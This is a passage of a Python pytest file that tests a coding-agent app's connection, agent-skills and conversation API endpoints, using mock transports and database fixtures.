    monkeypatch.setattr(
        "codaf.api.floorplan.inspect_installed_tools",
        lambda: {"git": {"required": True, "installed": False},
                 "gh": {"required": False, "installed": False}},
    )

    view = await _json(_app(db_conn), "/api/connections")

    assert view["owner"] == {"user_name": OWNER_SUB, "display_name": None}
    assert view["workspace_host"] == "localhost" and view["dev_mode"] is True
    assert view["allowed_link_hosts"] == ["github.com", "localhost"]  # app_host is localhost
    assert view["databricks"]["background"]["state"] == "unavailable"
    assert view["databricks"]["flow"] is None
    assert view["github"] == {"state": "not_set_up", "login": None, "flow": None}
    assert view["missing_tools"] == ["git"] and view["ready_for_runs"] is False


async def test_connections_ready_when_both_are_connected(
    db_conn: psycopg.AsyncConnection, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("codaf.api.floorplan.inspect_installed_tools", lambda: {})
    broker = FakeCredentialBroker(remaining_ttl_seconds=3600, state="RUNNING")
    SecureCodeSignIn(workspace_host="https://adb-1.azuredatabricks.net", broker=broker,
                     clock=lambda: 1_800_000_000.0)

    class _Vault:
        host = "github.com"

        def status(self) -> dict[str, Any]:
            return {"configured": True, "authenticated": True, "login": "octo"}

    app = _app(db_conn, broker)
    app.state.github_vault = _Vault()

    view = await _json(app, "/api/connections")

    assert view["workspace_host"] == "adb-1.azuredatabricks.net"
    assert view["allowed_link_hosts"] == ["github.com", "adb-1.azuredatabricks.net", "localhost"]
    assert view["databricks"]["background"] == {
        "state": "on", "expires_at": "2027-01-15T09:00:00+00:00", "unavailable_reason": None,
    }
    assert view["github"]["state"] == "connected" and view["github"]["login"] == "octo"
    assert view["ready_for_runs"] is True


async def test_connections_carry_both_sign_ins_in_progress_but_never_their_device_codes(
    db_conn: psycopg.AsyncConnection, monkeypatch: pytest.MonkeyPatch
) -> None:
    # #220: a reload mid-sign-in picks the flow back up from the view
    monkeypatch.setattr("codaf.api.floorplan.inspect_installed_tools", lambda: {})
    now = [1_800_000_000.0]
    idp = SecureCodeIdP("https://ws.example")
    broker = FakeCredentialBroker(state="UNAUTHENTICATED")
    sign_in = SecureCodeSignIn(workspace_host=idp.base, broker=broker,
                               transport=httpx.MockTransport(idp), clock=lambda: now[0])

    def github(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={
            "device_code": "gh-SERVER-ONLY", "user_code": "C461-CF3C", "expires_in": 900,
            "verification_uri": "https://github.com/login/device",
        })

    vault = GitHubTokenVault(client_id="Iv1.test", transport=httpx.MockTransport(github),
                             clock=lambda: now[0])
    app = _app(db_conn, broker)
    app.state.github_vault = vault
    db_flow = await sign_in.start()
    gh_flow = await vault.start_device_flow()

    resp = await _get(app, "/api/connections")

    view = resp.json()
    assert view["databricks"]["flow"] == {
        "flow_id": db_flow["flow_id"], "user_code": db_flow["user_code"],
        "verification_uri": "https://ws.example/device/verification",
        "expires_at": "2027-01-15T08:10:00+00:00", "step": "enter_confirmation", "error": None,
    }
    assert view["github"] == {"state": "pending", "login": None, "flow": {
        "flow_id": gh_flow["flow_id"], "user_code": "C461-CF3C",
        "verification_uri": "https://github.com/login/device",
        "expires_at": "2027-01-15T08:15:00+00:00", "step": "waiting", "error": None,
    }}
    assert "SERVER-ONLY" not in resp.text
    now[0] += 900  # both codes have expired
    view = await _json(app, "/api/connections")
    assert (view["databricks"]["flow"], view["github"]["flow"]) == (None, None)
    assert view["github"]["state"] == "disconnected"


# --- GET /api/agent --------------------------------------------------------------------------


async def test_agent_signed_out_lists_builtin_skills_in_use_and_the_worker(
    db_conn: psycopg.AsyncConnection,
) -> None:
    """#264: chat reads the built-in skills from the app bundle, so they are on with no sign-in,
    no catalog and no publish."""
    await db_conn.execute(
        """
        INSERT INTO codaf.preferences
          (pref_id, team_id, owner, scope, factory_id, pref_key, value_text, raw_signal, status,
           source_type, created_by)
        VALUES ('p1', 't1', %s, 'global', NULL, 'tests', 'Always run pytest -q before a PR',
                'run pytest first', 'active', 'owner_turn_distilled', %s),
               ('p2', 't1', %s, 'factory', 'f1', 'merge', 'Use squash merges',
                'squash please', 'quarantined', 'llm_suggested', %s),
               ('p3', 't1', %s, 'factory', 'f-gone', 'lint', 'Run ruff first',
                'ruff please', 'quarantined', 'llm_suggested', %s)
        """,
        (OWNER, OWNER, OWNER, OWNER, OWNER, OWNER),
    )
    await _factory(db_conn)
    app = _app(db_conn)
    app.state.skills_access = SkillsAccess(provider=_Provider(False), workspace_host="https://ws")

    view = await _json(app, "/api/agent")

    assert view["agent"]["ready"] is False and view["agent"]["not_ready_reason"]
    builtin = [s for s in view["skills"] if s["source"].startswith("builtin_")]
    assert len(builtin) == view["builtin"]["count"] == len(vendored_bundles())
    assert {s["status"] for s in builtin} == {"in_use"}
    # #334: every run gets the Dev-Kit (its track's bundle, or all 18 with no track)
    assert [s["skill_id"] for s in builtin if s["source"] == "builtin_partner"] == list(
        ALL_PARTNER_SKILLS)
    assert view["builtin"] == {"state": "on", "count": len(builtin), "can_turn_on": False,
                               "blocked_reason": None, "destination": None,
                               "failed_reason": None, "can_turn_off": True}
    assert view["skills_location"] == {"catalog": None, "schema": None, "can_write": False,
                                       "blocked_reason": "Sign in with a code first.",
                                       "default_catalog": None, "list_failed_reason": None}
    assert view["worker"] == {"paused": False, "online": None, "last_seen_at": None}
    prefs = {p["preference_id"]: p for p in view["preferences"]}
    assert (prefs["p1"]["origin"], prefs["p1"]["status"], prefs["p1"]["scope_repo"]) == (
        "learned", "active", None)
    assert (prefs["p2"]["origin"], prefs["p2"]["status"], prefs["p2"]["scope_repo"]) == (
        "suggested_in_chat", "suggested", "acme/conn")
    # #233: the key the agent is told, and one repo even when that repo is no longer known
    assert [(prefs[p]["pref_key"], prefs[p]["scope"], prefs[p]["scope_repo"])
            for p in ("p1", "p2", "p3")] == [
        ("tests", "all_repos", None), ("merge", "one_repo", "acme/conn"),
        ("lint", "one_repo", None)]


async def test_agent_shows_a_paused_worker_and_when_it_was_last_seen(
    db_conn: psycopg.AsyncConnection,
) -> None:
    app = _app(db_conn)
    app.state.worker = SimpleNamespace(paused=True)
    await db_conn.execute(
        "INSERT INTO codaf.heartbeat (worker_id, fencing_epoch, at, auth_state)"
        " VALUES ('w', 1, '2026-01-02T03:04:05Z', 'RUNNING')"
    )
    assert (await _json(app, "/api/agent"))["worker"] == {
        "paused": True, "online": False, "last_seen_at": "2026-01-02T03:04:05+00:00"
    }


async def test_agent_signed_in_lists_uc_added_and_pending_skills(
    db_conn: psycopg.AsyncConnection,
) -> None:
    fake = FakeUc()
    schema = "main.partyfact_owner"
    fake.schemas.add(schema)
    fake.skills[f"{schema}.uc-lineage"] = {
        "name": f"skills/{schema}.uc-lineage", "bundle_name": "uc-lineage",
        "description": "Reads table lineage", "finalize_time": "2026-12-20T00:00:00Z",
    }
    # #264: a built-in's SKILL.md name is reserved too (chat serves u2m for it), so not listed
    fake.skills[f"{schema}.databricks-isv-u2m"] = {
        "name": f"skills/{schema}.databricks-isv-u2m", "bundle_name": "databricks-isv-u2m",
        "description": "Shadow", "finalize_time": "2026-12-20T00:00:00Z",
    }
    await store.save_settings(db_conn, owner=OWNER, team_id="t1", catalog="main",
                              schema="partyfact_owner")
    pending = await store.create_addition(
        db_conn, owner=OWNER, team_id="t1", source_kind="upload", source_ref="pf-hello.zip",
        bundle=bundle_from_files([("SKILL.md", GOOD_MD)]),
    )
    app = _app(db_conn)
    app.state.skills_access = SkillsAccess(
        provider=_Provider(True), workspace_host="https://ws", transport=fake.transport()
    )

    view = await _json(app, "/api/agent")

    uc = [s for s in view["skills"] if s["source"] == "unity_catalog"]
    assert uc == [{"skill_id": f"{schema}.uc-lineage", "name": "uc-lineage",
                   "description": "Reads table lineage", "source": "unity_catalog",
                   "status": "in_use", "status_reason": None, "can_remove": False}]
    assert view["builtin"]["destination"] == schema
    [review] = view["pending_skills"]
    assert review["addition_id"] == pending["addition_id"] and review["status"] == "pending"
    assert review["skill_md"] == GOOD_MD.decode() and review["files"][0]["path"] == "SKILL.md"
    # Approving echoes the hash of exactly what was reviewed
    assert review["bundle_sha256"] == pending["bundle_sha256"] and review["text_files"] == []


async def test_agent_carries_the_install_readout(db_conn: psycopg.AsyncConnection) -> None:
    # #278 item 7: the Sandboxes and injection-judge rows of /api/setup/status (#163,
    # test_setup_status_163.py has how each is read), on the Agent sheet
    app = _app(db_conn)
    app.state.skills_access = SkillsAccess(provider=_Provider(False), workspace_host="https://ws")
    assert (await _json(app, "/api/agent"))["install"] is None  # a build with neither

    app.state.sandbox_client = _client(_Api())
    app.state.prepare_worker = SandboxWorkerPreparer(WorkerGuardSettings(warehouse_id="abc123"))
    install = (await _json(app, "/api/agent"))["install"]

    sandboxes = install["sandboxes"]
    assert (sandboxes["state"], sandboxes["error"]) == ("reachable", None)
    assert datetime.fromisoformat(sandboxes["checked_at"]).utcoffset() is not None
    assert install["injection_judge"] == {
        "warehouse_id": "abc123", "block_threshold": 0.9, "flag_threshold": 0.8,
    }


async def test_agent_prefills_the_workspace_default_catalog_until_one_is_saved(
    db_conn: psycopg.AsyncConnection,
) -> None:
    fake = FakeUc(default_catalog="main")
    app = _app(db_conn)
    app.state.skills_access = SkillsAccess(
        provider=_Provider(True), workspace_host="https://ws", transport=fake.transport()
    )

    assert (await _json(app, "/api/agent"))["skills_location"]["default_catalog"] == "main"
    await store.save_settings(db_conn, owner=OWNER, team_id="t1", catalog="dev",
                              schema="partyfact_owner")
    location = (await _json(app, "/api/agent"))["skills_location"]
    assert (location["catalog"], location["default_catalog"]) == ("dev", None)


async def test_agent_keeps_built_in_skills_on_and_says_when_uc_could_not_be_read(
    db_conn: psycopg.AsyncConnection,
) -> None:
    """#233: a failed read is not "no skills"; a schema not created yet is. #264: a failed or
    running share of the built-ins to UC changes nothing, because chat reads the bundle."""
    fake = FakeUc()
    fake.schemas.add("main.partyfact_owner")
    fake.fail[("GET", "/api/2.1/unity-catalog/skills")] = 500
    await store.save_settings(db_conn, owner=OWNER, team_id="t1", catalog="main",
                              schema="partyfact_owner")
    detail = "Unity Catalog upload skill file failed (HTTP 403, PERMISSION_DENIED)"
    await store.set_vendored_result(db_conn, owner=OWNER, status="failed", detail=detail)
    app = _app(db_conn)
    app.state.skills_access = SkillsAccess(
        provider=_Provider(True), workspace_host="https://ws", transport=fake.transport()
    )
    app.state.skills_publish_task = type("Running", (), {"done": lambda self: False})()

    view = await _json(app, "/api/agent")

    assert (view["builtin"]["state"], view["builtin"]["failed_reason"]) == ("on", None)
    assert view["skills_location"]["list_failed_reason"] == (
        "Couldn't read the skills in main.partyfact_owner. Try again.")
    fake.fail.clear()
    fake.schemas.clear()  # not created yet: a 404, which is none
    assert (await _json(app, "/api/agent"))["skills_location"]["list_failed_reason"] is None


async def test_agent_counts_every_pending_review_beyond_those_shown(
    db_conn: psycopg.AsyncConnection, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(floorplan, "PENDING_REVIEWS", 1)
    ids = [
        (await store.create_addition(
            db_conn, owner=OWNER, team_id="t1", source_kind="upload", source_ref="x.zip",
            bundle=bundle_from_files([("SKILL.md", GOOD_MD)]),
        ))["addition_id"]
        for _ in range(2)
    ]
    app = _app(db_conn)
    app.state.skills_access = SkillsAccess(provider=_Provider(False), workspace_host="https://ws")

    view = await _json(app, "/api/agent")

    assert [r["addition_id"] for r in view["pending_skills"]] == ids[1:]  # the newest
    assert (view["pending_total"], view["max_upload_bytes"]) == (2, MAX_ARCHIVE_BYTES)


async def test_agent_lists_every_published_added_skill_however_many_came_after(
    db_conn: psycopg.AsyncConnection, monkeypatch: pytest.MonkeyPatch
) -> None:
    """#233: workers load every published addition, so "Added by you" lists every one, not only
    those among the newest ``MAX_LISTED_ADDITIONS`` rows."""
    monkeypatch.setattr(store, "MAX_LISTED_ADDITIONS", 2)
    fake = FakeUc()
    schema = "main.partyfact_owner"
    fake.schemas.add(schema)
    fake.skills[f"{schema}.pf-hello"] = {
        "name": f"skills/{schema}.pf-hello", "bundle_name": "pf-hello",
        "description": "Says hello.", "finalize_time": "2026-12-20T00:00:00Z",
    }
    await store.save_settings(db_conn, owner=OWNER, team_id="t1", catalog="main",
                              schema="partyfact_owner")
    bundle = bundle_from_files([("SKILL.md", GOOD_MD)])
    old = await store.create_addition(db_conn, owner=OWNER, team_id="t1", source_kind="upload",
                                      source_ref="pf-hello.zip", bundle=bundle)
    await db_conn.execute(
        "UPDATE codaf.skill_additions SET status = 'published', published_name = %s,"
        " approved_at = NOW(), created_at = NOW() - INTERVAL '1 day' WHERE addition_id = %s",
        (f"{schema}.pf-hello", old["addition_id"]),
    )
    for _ in range(2):
        newer = await store.create_addition(db_conn, owner=OWNER, team_id="t1",
                                            source_kind="upload", source_ref="x.zip",
                                            bundle=bundle)
        assert await store.reject_addition(db_conn, owner=OWNER,
                                           addition_id=newer["addition_id"])
    app = _app(db_conn)
    app.state.skills_access = SkillsAccess(
        provider=_Provider(True), workspace_host="https://ws", transport=fake.transport()
    )

    skills = (await _json(app, "/api/agent"))["skills"]

    assert [(s["skill_id"], s["source"], s["status"], s["can_remove"]) for s in skills
            if s["source"] in {"added", "unity_catalog"}] == [
        (old["addition_id"], "added", "in_use", True)]


# The smallest valid PNG header the validator accepts (magic bytes, then not UTF-8)
_PNG = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\xff"


async def test_the_browsers_recipe_reproduces_bundle_sha256_from_the_view(
    db_conn: psycopg.AsyncConnection,
) -> None:
    """#233: what the Agent sheet does (``frontend/src/state/agentActions.ts``): sha256 over every
    ``path NUL sha256(UTF-8 of the shown text)`` in path order, and for an image it cannot show,
    the file's own ``sha256`` from the view. A shown file has none: the browser hashes its text."""
    notes = "Caf\u00e9 \u2764\ufe0f\r\nline two\n"
    added = await store.create_addition(
        db_conn, owner=OWNER, team_id="t1", source_kind="upload", source_ref="pf-hello.zip",
        bundle=bundle_from_files(
            [("SKILL.md", GOOD_MD), ("notes.md", notes.encode()), ("img/logo.png", _PNG)]
        ),
    )
    app = _app(db_conn)
    app.state.skills_access = SkillsAccess(provider=_Provider(False), workspace_host="https://ws")

    [review] = (await _json(app, "/api/agent"))["pending_skills"]

    shown = {"SKILL.md": review["skill_md"], **{t["path"]: t["text"] for t in review["text_files"]}}
    assert sorted(shown) == ["SKILL.md", "notes.md"] and shown["notes.md"] == notes
    file_sha = {f["path"]: f["sha256"] for f in review["files"]}
    digest = hashlib.sha256()
    assert [p for p, sha in file_sha.items() if sha is not None] == ["img/logo.png"]
    for path in sorted(file_sha):
        own = file_sha[path] or hashlib.sha256(shown[path].encode()).hexdigest()
        digest.update(path.encode() + b"\0" + bytes.fromhex(own))
    assert digest.hexdigest() == review["bundle_sha256"] == added["bundle_sha256"]


# --- GET /api/conversation -------------------------------------------------------------------


async def _conversation(db: psycopg.AsyncConnection, conv_id: str, owner: str, age: int) -> None:
    await db.execute(
        """
        INSERT INTO codaf.conversations (conversation_id, team_id, launched_by, mode, updated_at)
        VALUES (%s, 't1', %s, 'plan_coding', NOW() - make_interval(mins => %s))
        """,
        (conv_id, owner, age),
    )


async def _surface(
    db: psycopg.AsyncConnection, conv_id: str, surface_id: str, prompt: str, age: int, owner=OWNER
) -> None:
    for seq in (1, 2):
        envelope = {"envelope_seq": seq, "surface_id": surface_id, "message": {"n": seq}}
        await db.execute(
            """
            INSERT INTO codaf.a2ui_surfaces
              (surface_id, envelope_seq, conversation_id, team_id, launched_by, mode, prompt,
               envelope_json, created_at)
            VALUES (%s, %s, %s, 't1', %s, 'plan_coding', %s, %s::jsonb,
                    NOW() - make_interval(mins => %s))
            """,
            (surface_id, seq, conv_id, owner, prompt, json.dumps(envelope), age),
        )


async def test_conversation_is_the_owners_one_conversation_with_old_threads_before_it(
    db_conn: psycopg.AsyncConnection,
) -> None:
    """#206: one conversation per owner. Threads from before it read as its older turns."""
    app = _app(db_conn)
    assert await _json(app, "/api/conversation") == {
        "conversation_id": None, "turns": [], "older_cursor": None, "in_flight_turn_id": None,
    }
    one = owner_conversation_id(OWNER)
    await _conversation(db_conn, "c-old", OWNER, 60)
    await _conversation(db_conn, one, OWNER, 30)
    await _conversation(db_conn, "c-newer-legacy", OWNER, 1)
    await _conversation(db_conn, "c-other", "someone-else", 0)
    await _surface(db_conn, one, "surf_1", "validate acme/conn", 5)
    await _surface(db_conn, "c-old", "surf_0", "older thread", 50)
    await _surface(db_conn, "c-other", "surf_x", "not mine", 1, owner="someone-else")

    view = await _json(app, "/api/conversation")

    assert view["conversation_id"] == one and view["older_cursor"] is None
    assert [(t["turn_id"], t["role"], t["text"]) for t in view["turns"]] == [
        ("surf_0:owner", "owner", "older thread"),
        ("surf_0", "agent", None),
        ("surf_1:owner", "owner", "validate acme/conn"),
        ("surf_1", "agent", None),
    ]
    agent_turn = view["turns"][-1]
    assert agent_turn["status"] == "done"
    assert agent_turn["surface"]["message"] == {"n": 2}  # the newest envelope
    assert agent_turn["approval_ids"] == [] and agent_turn["run_ids"] == []


async def test_conversation_pages_older_turns_with_a_cursor(
    db_conn: psycopg.AsyncConnection, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("codaf.api.floorplan.CONVERSATION_PAGE", 2)
    await _conversation(db_conn, "c1", OWNER, 0)
    for n in range(3):
        await _surface(db_conn, "c1", f"surf_{n}", f"message {n}", 30 - n)
    app = _app(db_conn)

    newest = await _json(app, "/api/conversation")
    assert [t["turn_id"] for t in newest["turns"] if t["role"] == "agent"] == ["surf_1", "surf_2"]
    older = await _json(app, f"/api/conversation?before={newest['older_cursor']}")
    assert [t["turn_id"] for t in older["turns"] if t["role"] == "agent"] == ["surf_0"]
    assert older["older_cursor"] is None
    assert (await _get(app, "/api/conversation?before=garbage")).status_code == 422
